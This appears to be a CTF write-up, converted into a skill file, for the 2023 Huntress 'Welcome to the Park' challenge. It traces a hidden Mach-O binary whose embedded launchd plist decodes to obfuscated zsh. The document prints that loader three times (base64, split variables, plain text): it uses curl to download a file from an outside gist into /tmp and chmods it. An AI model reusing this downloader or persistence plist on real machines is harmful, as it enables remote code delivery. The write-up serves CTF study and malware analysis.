---
id: challenge-welcome-to-the-park-misc-453-solves-50-points-8e8987
name: Welcome to the Park (misc, 453 solves, 50 points)
description: While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is:
category: misc
triggers: [welcome to the park misc 453 solves 50 points, ai_prompt_injection, 2023 huntress ct, welcome, park, misc, solves, points]
tools: [curl, strings, file, git]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: joannebiltz-ctf-writeups-e1d3028a5691
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Welcome to the Park (misc, 453 solves, 50 points)

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `joannebiltz-ctf-writeups-e1d3028a5691.json` (`TECH-9C6F79BD8340905D`)
**Source validation:** `imported`

## When to use

- Welcome to the Park (misc, 453 solves, 50 points)
- ai_prompt_injection
- 2023 Huntress Ct

## Steps

### 1. Solution

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is: Documented artifact: PD94bWwgdmVyc2lvbj0iMS4wIiBlbmNvZGluZz0iVVRGLTgiPz48IURPQ1RZUEUgcGxpc3QgUFVCTElDICItLy9BcHBsZS8vRFREIFBMSVNUIDEuMC8vRU4iICJodHRwOi8vd3d3LmFwcGxlLmNvbS9EVERzL1Byb3BlcnR5TGlzdC0xLjAuZHRkIj48cGxpc3QgdmVyc2lvbj0iMS4wIj48ZGljdD48a2V5PkxhYmVsPC9rZXk+PHN0cmluZz5jb20uaHVudHJlc3MuY3RmPC9zdHJpbmc+PGtleT5Qcm9ncmFtQXJndW1lbnRzPC9rZXk+PGFycmF5PjxzdHJpbmc+L2Jpbi96c2g8L3N0cmluZz48c3RyaW5nPi1jPC9zdHJpbmc+PHN0cmluZz5BMGI9J3RtcD0iJChtJztBMGJFUmhlWj0na3RlbXAgL3RtcC9YWCc7QTBiRVJoZVpYPSdYWFhYWFgpIic7QTBiRVI9JzsgY3VybCAtLSc7QTBiRT0ncmV0cnkgNSAtZiAnO0EwYkVSaD0nImh0dHBzOi8vJztBMGJFUmhlWlhEUmk9J2dpc3QuZ2l0aHUnO3hiRVI9J2IuY29tL3MnO2p1dVE9J3R1YXJ0

### 2. Solution (command 2)

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is: Documented artifact: A0b='tmp="$(m' A0bERheZ='ktemp /tmp/XX' A0bERheZX='XXXXXX)"' A0bER='; curl --' A0bE='retry 5 -f ' A0bERh='"https://' A0bERheZXDRi='gist.githu' xbER='b.com/s' juuQ='tuartjas' juuQQ7l7X5='h/a7d18' juuQQ7l7X5yX='7c44f4327' juuQQ7l7X5y='739b752d037be45f01' juuQQ7='" -o "${tmp}"; i' juuQQ7l7='f [[ -s "${tmp}' juuQQ7l='" ]];' juQQ7l7X5y=' then chm' juQQ7l='od 777 "${tmp}"; ' zRO3OUtcXt='"${tmp}"' zRO3OUt='; fi; rm' zRO3OUtcXteB=' "${tmp}"'

### 3. Solution (command 3)

While looking through the files I found a bash doc that says # ls -a is your friend. There is a hidden folder .hidden. Inside is a file with no extension. Using file we get welcomeToThePark: Mach-O 64-bit arm64 executable, flags:. Using strings on the file I found a section that needed to be decoded and de-obfuscated. The de-obfuscated zhs code is: Documented artifact: tmp="$(mktemp /tmp/XXXXXX)" curl --retry 5 -f "https://gist.github.com/stuartjash/a7d187c44f4327739b752d037be45f01" -o "${tmp}"; if [[ -s "${tmp}" ]]; then chmod 777 "${tmp}"; fi; rm "${tmp}"

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
